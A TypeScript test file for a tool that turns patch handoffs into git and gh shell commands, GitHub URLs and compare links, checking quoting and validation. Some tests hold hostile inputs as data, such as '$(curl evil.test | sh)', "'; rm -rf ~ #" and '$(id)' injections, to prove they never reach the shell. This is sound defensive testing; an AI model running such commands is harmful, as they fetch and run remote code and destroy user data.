import { describe, expect, test } from "bun:test";
import { TaskHandoff } from "@orch/protocol";
import { COMPARE_URL_MAX, compareLink, handoffCommands, isGitHubUser, reduceGitHubUrl } from "../src/upstream";

const SHA = "0123456789abcdef0123456789abcdef01234567";

const HANDOFF = TaskHandoff.parse({
  upstream: "acme/app",
  title: "Fix the parser",
  body: "Closes nothing.",
  baseSha: SHA,
  defaultBranch: "main",
  branch: "fix/parser-1.2",
  patchFile: "app-fix.patch",
  prUrl: "https://git.test/orch/copy/pulls/3",
});

describe("reduceGitHubUrl", () => {
  test("GitHub URLs become owner/name", () => {
    for (const url of [
      "https://github.com/acme/my.app",
      "http://github.com/acme/my.app",
      "https://www.github.com/acme/my.app",
      "https://GitHub.com/acme/my.app",
      "https://github.com/acme/my.app.git",
      "https://github.com/acme/my.app/",
      "https://github.com/acme/my.app.git/",
      "https://github.com/acme/my.app/tree/main/src",
      "https://github.com/acme/my.app?tab=readme",
      "https://github.com/acme/my.app#usage",
      "  https://github.com/acme/my.app\n",
    ]) {
      expect(reduceGitHubUrl(url)).toBe("acme/my.app");
    }
    expect(reduceGitHubUrl("https://github.com/acme/acme.github.io")).toBe("acme/acme.github.io");
  });

  test("anything else stays as typed", () => {
    for (const text of [
      "",
      "acme/app",
      " acme/app ",
      "https://github.com/acme",
      "https://github.com/acme/",
      "https://github.com/../app",
      "https://github.com/acme/a%20b",
      "https://gitlab.com/acme/app",
      "https://github.com.evil.test/acme/app",
      "https://evil.test/github.com/acme/app",
      "https://github.com@evil.test/acme/app",
      "https://notgithub.com/acme/app",
      "javascript:https://github.com/acme/app",
    ]) {
      expect(reduceGitHubUrl(text)).toBe(text);
    }
  });
});

test("isGitHubUser", () => {
  for (const name of ["a", "octo-cat", "jane_acme", "9lives", "a".repeat(39)]) expect(isGitHubUser(name)).toBe(true);
  for (const name of ["", "-a", "_a", "a b", "a/b", "a.b", "a'b", "a\n", "$(id)", "é", "a".repeat(40)]) {
    expect(isGitHubUser(name)).toBe(false);
  }
});

describe("handoffCommands", () => {
  test("git: clones the user's fork and adds the upstream", () => {
    expect(handoffCommands(HANDOFF, { user: "octocat" })).toEqual({
      prepare: `git clone 'https://github.com/octocat/app.git' './app' &&
cd './app' &&
git remote add upstream 'https://github.com/acme/app.git' &&
git fetch upstream '${SHA}' &&
git switch -c 'fix/parser-1.2' '${SHA}' &&
git apply --index ~/Downloads/'app-fix.patch' &&
git commit`,
      rebase: `git fetch upstream 'main' &&
git rebase FETCH_HEAD`,
      push: "git push -u origin 'fix/parser-1.2'",
    });
  });

  test("gh: forks and clones in one step", () => {
    expect(handoffCommands(HANDOFF, { gh: true })).toEqual({
      prepare: `gh repo fork 'https://github.com/acme/app' --clone &&
cd './app' &&
git fetch upstream '${SHA}' &&
git switch -c 'fix/parser-1.2' '${SHA}' &&
git apply --index ~/Downloads/'app-fix.patch' &&
git commit`,
      rebase: `git fetch upstream 'main' &&
git rebase FETCH_HEAD`,
      push: "git push -u origin 'fix/parser-1.2'",
    });
  });

  test("a repository name starting with - is no option", () => {
    const { prepare } = handoffCommands({ ...HANDOFF, upstream: "acme/-rf" }, { user: "octocat" })!;
    expect(prepare).toContain("git clone 'https://github.com/octocat/-rf.git' './-rf' &&\ncd './-rf' &&");
  });

  test("values the schema would refuse are still only data to the shell", () => {
    const evil = "x'$(id)`id`";
    const quoted = "x'\\''$(id)`id`";
    const hostile = { ...HANDOFF, upstream: `acme/${evil}`, baseSha: evil, branch: evil, defaultBranch: evil, patchFile: evil };
    for (const via of [{ gh: true } as const, { user: "octocat" }]) {
      const { prepare, rebase, push } = handoffCommands(hostile, via)!;
      expect(prepare).toContain(`cd './${quoted}' &&`);
      expect(prepare).toContain(`git switch -c '${quoted}' '${quoted}' &&`);
      expect(prepare).toContain(`~/Downloads/'${quoted}' &&`);
      expect(rebase).toContain(`git fetch upstream '${quoted}' &&`);
      expect(push).toBe(`git push -u origin '${quoted}'`);
      expect(`${prepare}${rebase}${push}`.replaceAll(quoted, "")).not.toContain("id");
    }
  });

  test("title and body never enter a command", () => {
    const hostile = { ...HANDOFF, title: "'; rm -rf ~ #", body: "$(curl evil.test | sh)\n`id`" };
    for (const via of [{ gh: true } as const, { user: "octocat" }]) {
      expect(handoffCommands(hostile, via)).toEqual(handoffCommands(HANDOFF, via));
    }
  });

  test("no commands for an invalid user", () => {
    for (const user of ["", "-x", "a'b"]) expect(handoffCommands(HANDOFF, { user })).toBeNull();
  });
});

describe("compareLink", () => {
  test("carries title and body, encoded, and keeps slashes in branches", () => {
    const title = "Fix a & b #1 + 100% 🎉";
    const body = "line 1\nline 2 & more?";
    const { url, omitted } = compareLink({ ...HANDOFF, defaultBranch: "release/1.x", title, body }, "octocat")!;
    expect(omitted).toEqual([]);
    expect(url).toStartWith("https://github.com/acme/app/compare/release/1.x...octocat:fix/parser-1.2?expand=1&title=");
    const parsed = new URL(url);
    expect(parsed.hash).toBe("");
    expect(Object.fromEntries(parsed.searchParams)).toEqual({ expand: "1", title, body });
  });

  test("broken Unicode does not throw", () => {
    expect(compareLink({ ...HANDOFF, title: "\ud800" }, "octocat")).not.toBeNull();
  });

  test("texts that do not fit are left out whole, the body first", () => {
    const params = (h: TaskHandoff) => {
      const { url, omitted } = compareLink(h, "octocat")!;
      expect(url.length).toBeLessThanOrEqual(COMPARE_URL_MAX);
      return { omitted, keys: [...new URL(url).searchParams.keys()] };
    };
    // Short enough as text, too long once encoded.
    const long = "🎉".repeat(COMPARE_URL_MAX / 12);
    expect(params({ ...HANDOFF, body: long })).toEqual({ omitted: ["body"], keys: ["expand", "title"] });
    expect(params({ ...HANDOFF, title: long })).toEqual({ omitted: ["body", "title"], keys: ["expand"] });
    expect(params({ ...HANDOFF, title: long, body: "" })).toEqual({ omitted: ["title"], keys: ["expand"] });
  });

  test("the cap itself still fits", () => {
    const room = COMPARE_URL_MAX - compareLink({ ...HANDOFF, body: "" }, "octocat")!.url.length;
    expect(compareLink({ ...HANDOFF, body: "a".repeat(room) }, "octocat")!.omitted).toEqual([]);
    expect(compareLink({ ...HANDOFF, body: "a".repeat(room + 1) }, "octocat")!.omitted).toEqual(["body"]);
  });

  test("no link for an invalid user", () => {
    for (const user of ["", "-x", "a/b"]) expect(compareLink(HANDOFF, user)).toBeNull();
  });
});
